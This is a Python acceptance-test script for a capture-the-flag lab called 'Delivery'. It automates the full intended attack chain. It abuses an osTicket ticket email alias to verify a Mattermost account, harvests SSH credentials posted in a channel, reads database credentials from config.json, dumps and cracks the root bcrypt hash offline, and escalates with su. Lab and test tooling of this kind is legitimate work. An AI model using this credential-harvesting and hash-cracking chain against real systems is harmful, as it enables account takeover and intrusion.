#!/usr/bin/env python3
"""Player-side acceptance for Delivery's real business and attack paths.

Only public HTTP, SMTP-triggered application behavior, and SSH are used to
obtain Flags. The CI manifest is an expected-answer source only.
"""
from __future__ import annotations

import json
import os
import re
import bcrypt
import time
from pathlib import Path
from urllib.parse import urlparse, parse_qs, urljoin

import paramiko
import requests
from bs4 import BeautifulSoup

LANDING = os.environ.get("DELIVERY_LANDING_URL", "http://delivery.trytopwn.test")
HELPDESK = os.environ.get("DELIVERY_HELPDESK_URL", "http://helpdesk.delivery.trytopwn.test")
MATTERMOST = os.environ.get("DELIVERY_MATTERMOST_URL", "http://delivery.trytopwn.test:8065")
SSH_PORT = int(os.environ.get("DELIVERY_SSH_PORT", "2222"))
TICKET_EMAIL = "delivery-e2e@example.net"
MM_USER = "deliverye2e"
MM_PASSWORD = "E2E-Player-Password-2026!"
MANIFEST = Path(os.environ.get("DELIVERY_RELEASE_MANIFEST", "labs/delivery/flags/releases/0.1.0.json"))
STATE = Path(os.environ.get("DELIVERY_E2E_STATE", "/tmp/delivery-e2e-state.json"))


def require(condition, message):
    if not condition:
        raise AssertionError(message)


def wait_for(url, timeout=180):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        try:
            response = requests.get(url, timeout=5)
            if response.ok:
                return response
            last = "HTTP %s" % response.status_code
        except Exception as exc:
            last = type(exc).__name__
        time.sleep(2)
    raise AssertionError("service did not become ready: %s (%s)" % (url, last))


def parse_hidden(form):
    data = {}
    for field in form.select('input[type="hidden"][name]'):
        data[field["name"]] = field.get("value", "")
    return data


def check_public_business():
    landing = wait_for(LANDING + "/")
    soup = BeautifulSoup(landing.text, "html.parser")
    require(soup.select_one("h1") is not None, "public landing page heading missing")
    links = [urljoin(LANDING + "/", item.get("href", "")) for item in soup.select("a[href]")]
    require(any("helpdesk.delivery.trytopwn.test" in item for item in links), "landing page HelpDesk navigation missing")
    require(any("delivery.trytopwn.test:8065" in item for item in links), "landing page workspace navigation missing")

    workspace = wait_for(MATTERMOST + "/")
    require("mattermost" in workspace.text.lower(), "Mattermost browser application shell missing")
    wait_for(HELPDESK + "/")
    wait_for(MATTERMOST + "/api/v4/system/ping")


def create_ticket():
    session = requests.Session()
    deadline = time.time() + 180
    response = None
    while time.time() < deadline:
        try:
            response = session.get(HELPDESK + "/open.php", timeout=5)
            if response.ok:
                break
        except requests.RequestException:
            pass
        time.sleep(2)
    require(response is not None and response.ok, "osTicket guest form did not become ready")
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.select_one("form#ticketForm")
    require(form is not None, "osTicket guest ticket form missing")

    stylesheets = [item.get("href") for item in soup.select('link[rel~="stylesheet"][href]')]
    require(stylesheets, "osTicket page has no stylesheet references")
    asset = session.get(urljoin(HELPDESK + "/", stylesheets[0]), timeout=15)
    require(asset.ok and "text/css" in asset.headers.get("content-type", "").lower(),
            "osTicket stylesheet is not delivered as a real CSS asset")

    data = parse_hidden(form)
    data.update({
        "a": "open",
        "name": "Delivery E2E Learner",
        "email": TICKET_EMAIL,
        "subject": "Delivery E2E support request",
        "message": "Please confirm the delivery status for reference E2E-2026.",
    })
    topic = form.select_one('select[name="topicId"]')
    if topic:
        options = [o.get("value") for o in topic.select("option") if o.get("value")]
        require(options, "osTicket has no public help topic")
        data["topicId"] = options[0]
    for element in form.select("input[name], textarea[name], select[name]"):
        name = element.get("name")
        if not name or name in data or name in ("captcha",):
            continue
        if element.name == "textarea":
            data[name] = "Delivery E2E message"
        elif element.name == "select":
            options = [o.get("value") for o in element.select("option") if o.get("value")]
            if options:
                data[name] = options[0]
        elif element.get("type") not in ("submit", "button", "reset", "file"):
            data[name] = element.get("value", "Delivery E2E")

    # osTicket randomizes dynamic form field names; bind required values by
    # their visible labels rather than assuming static POST keys.
    for label in form.select("label"):
        label_text = label.get_text(" ", strip=True).lower()
        control = label.find(["input", "textarea", "select"])
        if control is None and label.get("for"):
            control = form.find(id=label.get("for"))
        if control is None or not control.get("name"):
            continue
        field_name = control["name"]
        if "email address" in label_text:
            data[field_name] = TICKET_EMAIL
        elif "full name" in label_text:
            data[field_name] = "Delivery E2E Learner"
        elif "issue summary" in label_text or "subject" in label_text:
            data[field_name] = "Delivery E2E support request"
        elif "describe your issue" in label_text or "message" in label_text:
            data[field_name] = "Please confirm the delivery status for reference E2E-2026."

    response = session.post(HELPDESK + "/open.php", data=data, timeout=30)
    require(response.ok, "osTicket ticket submission failed: HTTP %s" % response.status_code)
    soup = BeautifulSoup(response.text, "html.parser")
    alias = soup.select_one(".ticket-reply-address strong")
    require(alias is not None, "ticket alias missing: " + soup.get_text(" ", strip=True)[-1000:])
    address = alias.get_text(strip=True)
    match = re.fullmatch(r"([0-9]+)@delivery\.trytopwn\.test", address, re.I)
    require(match is not None, "unexpected generated ticket alias: %s" % address)
    return session, match.group(1), address


def register_mattermost(alias):
    payload = {
        "email": alias,
        "username": MM_USER,
        "password": MM_PASSWORD,
        "first_name": "Delivery",
        "last_name": "Learner",
    }
    response = requests.post(MATTERMOST + "/api/v4/users", json=payload, timeout=30)
    require(response.status_code in (200, 201),
            "Mattermost registration failed: HTTP %s %s" % (response.status_code, response.text[:250]))
    user = response.json()
    require(user.get("email") == alias, "Mattermost did not register the generated ticket alias")
    return user["id"]


def ticket_thread(session, ticket_number, timeout=120):
    # The ticket number alone must not disclose the thread to a different
    # contact address. Use a separate session so this negative test cannot
    # affect the legitimate ticket-status session below.
    invalid_session = requests.Session()
    invalid_page = invalid_session.get(HELPDESK + "/login.php", timeout=15)
    invalid_soup = BeautifulSoup(invalid_page.text, "html.parser")
    invalid_form = invalid_soup.select_one("form#clientLogin")
    require(invalid_form is not None, "osTicket ticket status form missing for negative test")
    invalid_data = parse_hidden(invalid_form)
    invalid_data.update({"lemail": "not-the-ticket-owner@example.net", "lticket": ticket_number})
    invalid_response = invalid_session.post(
        HELPDESK + "/login.php", data=invalid_data, allow_redirects=False, timeout=20
    )
    invalid_location = invalid_response.headers.get("Location", "")
    require(
        not (invalid_response.is_redirect and "tickets.php" in invalid_location)
        and "Delivery E2E support request" not in invalid_response.text
        and "do_verify_email" not in invalid_response.text,
        "osTicket exposed a ticket thread to an incorrect contact email",
    )

    response = session.get(HELPDESK + "/login.php", timeout=15)
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.select_one("form#clientLogin")
    require(form is not None, "osTicket ticket status form missing")
    data = parse_hidden(form)
    data.update({"lemail": TICKET_EMAIL, "lticket": ticket_number})
    response = session.post(HELPDESK + "/login.php", data=data, allow_redirects=True, timeout=20)
    require(response.ok, "osTicket ticket status login failed: HTTP %s" % response.status_code)

    deadline = time.time() + timeout
    while time.time() < deadline:
        page = session.get(HELPDESK + "/tickets.php", timeout=15)
        candidates = [page.text] if page.ok else []
        if page.ok:
            soup = BeautifulSoup(page.text, "html.parser")
            for link in soup.select("a[href]"):
                href = link.get("href", "")
                if "tickets.php?id=" in href:
                    detail = session.get(urljoin(HELPDESK + "/", href), timeout=15)
                    if detail.ok:
                        candidates.append(detail.text)
        for html in candidates:
            if "do_verify_email" in html:
                visible = BeautifulSoup(html, "html.parser").get_text(" ", strip=True)
                require("Delivery E2E support request" in visible,
                        "original ticket subject is missing from the ticket thread")
                require("Please confirm the delivery status" in visible,
                        "original ticket message is missing from the ticket thread")
                return html
        time.sleep(2)
    raise AssertionError("Mattermost verification email did not appear in the real osTicket ticket thread")


def verify_mattermost_email(thread_html):
    invalid_response = requests.post(
        MATTERMOST + "/api/v4/users/email/verify", json={"token": "invalid-verification-token"}, timeout=20
    )
    require(invalid_response.status_code == 400,
            "Mattermost accepted an invalid email-verification token")

    soup = BeautifulSoup(thread_html, "html.parser")
    links = [a.get("href", "") for a in soup.select("a[href]")]
    link = next((value for value in links if "do_verify_email" in value), None)
    if not link:
        match = re.search(r"(https?://[^\s\"'<>]*do_verify_email[^\s\"'<>]*)", thread_html)
        link = match.group(1) if match else None
    require(link is not None, "verification URL not found in ticket thread")
    parsed = urlparse(link)
    token = parse_qs(parsed.query).get("token", [None])[0]
    require(token, "verification URL contains no token")
    response = requests.post(MATTERMOST + "/api/v4/users/email/verify", json={"token": token}, timeout=20)
    require(response.status_code in (200, 201),
            "Mattermost email verification failed: HTTP %s %s" % (response.status_code, response.text[:250]))


def mattermost_channel_flag(user_id, expected_flag):
    invalid = requests.post(MATTERMOST + "/api/v4/users/login", json={
        "login_id": MM_USER,
        "password": "incorrect-password-for-regression",
    }, timeout=20)
    require(invalid.status_code == 401, "Mattermost accepted an invalid password")

    response = requests.post(MATTERMOST + "/api/v4/users/login", json={
        "login_id": MM_USER,
        "password": MM_PASSWORD,
    }, timeout=20)
    require(response.ok, "Mattermost login failed after email verification")
    token = response.headers.get("Token")
    require(token, "Mattermost login returned no session token")
    headers = {"Authorization": "Bearer " + token}

    team_response = requests.get(MATTERMOST + "/api/v4/teams/name/delivery", headers=headers, timeout=20)
    require(team_response.ok, "Mattermost Delivery team unavailable")
    team = team_response.json()
    require(team.get("type") == "O" and team.get("allow_open_invite") is True,
            "Delivery team is not configured for public discovery and open membership")
    join = requests.post(MATTERMOST + "/api/v4/teams/%s/members" % team["id"], headers=headers,
                         json={"team_id": team["id"], "user_id": user_id}, timeout=20)
    require(join.status_code in (200, 201),
            "new Mattermost user could not join the public Delivery team: HTTP %s" % join.status_code)

    channels_response = requests.get(MATTERMOST + "/api/v4/teams/%s/channels" % team["id"],
                                     headers=headers, timeout=20)
    require(channels_response.ok, "Mattermost channels unavailable")
    channel = next((item for item in channels_response.json() if item.get("name") == "internal"), None)
    require(channel is not None, "Internal channel missing")
    join_channel = requests.post(MATTERMOST + "/api/v4/channels/%s/members" % channel["id"], headers=headers,
                                 json={"user_id": user_id}, timeout=20)
    require(join_channel.status_code in (200, 201),
            "new Mattermost user could not join the public Internal channel: HTTP %s" % join_channel.status_code)

    # The target is healthy only after startup seeding completes, but poll
    # the real API as well to avoid a transient read immediately after startup.
    deadline = time.time() + 60
    messages = []
    hint_message = None
    while time.time() < deadline:
        posts_response = requests.get(
            MATTERMOST + "/api/v4/channels/%s/posts?per_page=100" % channel["id"],
            headers=headers, timeout=20
        )
        require(posts_response.ok, "could not read Internal channel posts")
        messages = [post.get("message", "") for post in posts_response.json().get("posts", {}).values()]
        hint_message = next((message for message in messages if "Password hygiene reminder:" in message), None)
        if any(expected_flag in message for message in messages) and hint_message is not None:
            break
        time.sleep(1)
    require(any(expected_flag in message for message in messages),
            "Web Flag not found in the real Internal channel after waiting for startup seed")
    require(hint_message is not None, "root password-pattern hint is missing from Internal channel")
    hint = re.search(r"shared base phrase,\s*([^,\s]+),\s*followed by two digits", hint_message)
    require(hint is not None, "root password-pattern hint is not usable")
    base_phrase = hint.group(1)
    ssh_message = next((message for message in messages if message.startswith("maildeliverer:")), None)
    require(ssh_message is not None, "Internal channel SSH account credential is missing")
    ssh_match = re.fullmatch(r"maildeliverer:([^\s]+)(?:\s|$)[\s\S]*", ssh_message)
    require(ssh_match is not None, "Internal channel SSH credential format is invalid")
    ssh_password = ssh_match.group(1)

    logout = requests.post(MATTERMOST + "/api/v4/users/logout", headers=headers, timeout=20)
    require(logout.status_code == 200, "Mattermost logout failed")
    relogin = requests.post(MATTERMOST + "/api/v4/users/login", json={
        "login_id": MM_USER,
        "password": MM_PASSWORD,
    }, timeout=20)
    require(relogin.ok and relogin.headers.get("Token"), "Mattermost re-login failed after logout")
    return base_phrase, ssh_password


def ssh_command(client, command):
    _, stdout, stderr = client.exec_command(command, timeout=20)
    output = stdout.read().decode("utf-8", "replace").strip()
    error = stderr.read().decode("utf-8", "replace").strip()
    status = stdout.channel.recv_exit_status()
    require(status == 0, "SSH command failed: %s" % error[:250])
    return output


def crack_root_password(root_hash, base_phrase):
    """Recover the real Mattermost bcrypt hash with a small offline candidate set.

    The internal channel discloses the base phrase and the two-digit suffix
    pattern. Each candidate is checked against the extracted bcrypt hash
    locally; no authentication endpoint is used as an online oracle.
    """
    encoded_hash = root_hash.encode("utf-8")
    for number in range(100):
        candidate = base_phrase + ("%02d" % number)
        if bcrypt.checkpw(candidate.encode("utf-8"), encoded_hash):
            return candidate
    raise AssertionError("offline bcrypt dictionary recovery did not recover the Mattermost root password")


def ssh_stages(expected_user_flag, expected_root_flag, base_phrase, ssh_password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect("127.0.0.1", port=SSH_PORT, username="maildeliverer",
                   password=ssh_password, timeout=20, banner_timeout=20)
    try:
        user_flag = ssh_command(client, "cat /home/maildeliverer/user.txt")
        require(user_flag == expected_user_flag, "SSH User Flag mismatch")
        print("PASS: User stage — Flag retrieved through the real OpenSSH account")

        config_text = ssh_command(client, "cat /opt/mattermost/config/config.json")
        config = json.loads(config_text)
        dsn = config["SqlSettings"]["DataSource"]
        match = re.match(r"([^:]+):([^@]+)@tcp\(127\.0\.0\.1:3306\)/mattermost", dsn)
        require(match is not None, "Mattermost database DSN not exposed in config")
        db_user, db_password = match.groups()
        query = "mysql -h127.0.0.1 -u%s -p'%s' mattermost -Nse \"SELECT Password FROM Users WHERE Username='root' LIMIT 1\"" % (db_user, db_password)
        root_hash = ssh_command(client, query)
        require(root_hash.startswith("$2"), "Mattermost root bcrypt hash not found")
        root_password = crack_root_password(root_hash, base_phrase)

        channel = client.get_transport().open_session()
        channel.get_pty()
        channel.exec_command("su - root -c 'cat /root/root.txt'")
        prompt = b""
        deadline = time.time() + 5
        while time.time() < deadline and b"Password:" not in prompt:
            if channel.recv_ready():
                prompt += channel.recv(4096)
            else:
                time.sleep(0.1)
        channel.send(root_password + "\n")
        output = prompt
        deadline = time.time() + 15
        while time.time() < deadline:
            if channel.recv_ready():
                output += channel.recv(4096)
            if channel.exit_status_ready():
                break
            time.sleep(0.2)
        if channel.recv_ready():
            output += channel.recv(4096)
        text = output.decode("utf-8", "replace")
        require(expected_root_flag in text, "Root Flag not obtained through the real su authentication path")
        print("PASS: Root stage — Flag retrieved after offline bcrypt recovery and real su authentication")
        return root_password
    finally:
        client.close()


def main():
    manifest = json.loads(MANIFEST.read_text(encoding="utf-8"))
    flags = manifest["flags"]
    require(set(flags) == {"web", "user", "root"}, "release manifest must contain web/user/root Flags")
    check_public_business()
    session, ticket_number, alias = create_ticket()
    user_id = register_mattermost(alias)
    thread = ticket_thread(session, ticket_number)
    verify_mattermost_email(thread)
    base_phrase, ssh_password = mattermost_channel_flag(user_id, flags["web"])
    print("PASS: Web stage — Flag retrieved from the real Mattermost Internal channel")
    root_password = ssh_stages(flags["user"], flags["root"], base_phrase, ssh_password)
    STATE.write_text(json.dumps({
        "ticket_number": ticket_number,
        "ticket_email": TICKET_EMAIL,
        "mattermost_username": MM_USER,
    }, indent=2) + "\n", encoding="utf-8")
    print("PASS: ticket business flow -> real SMTP/osTicket verification -> Internal Web Flag -> SSH User Flag -> offline bcrypt cracking -> su Root Flag")



if __name__ == "__main__":
    main()
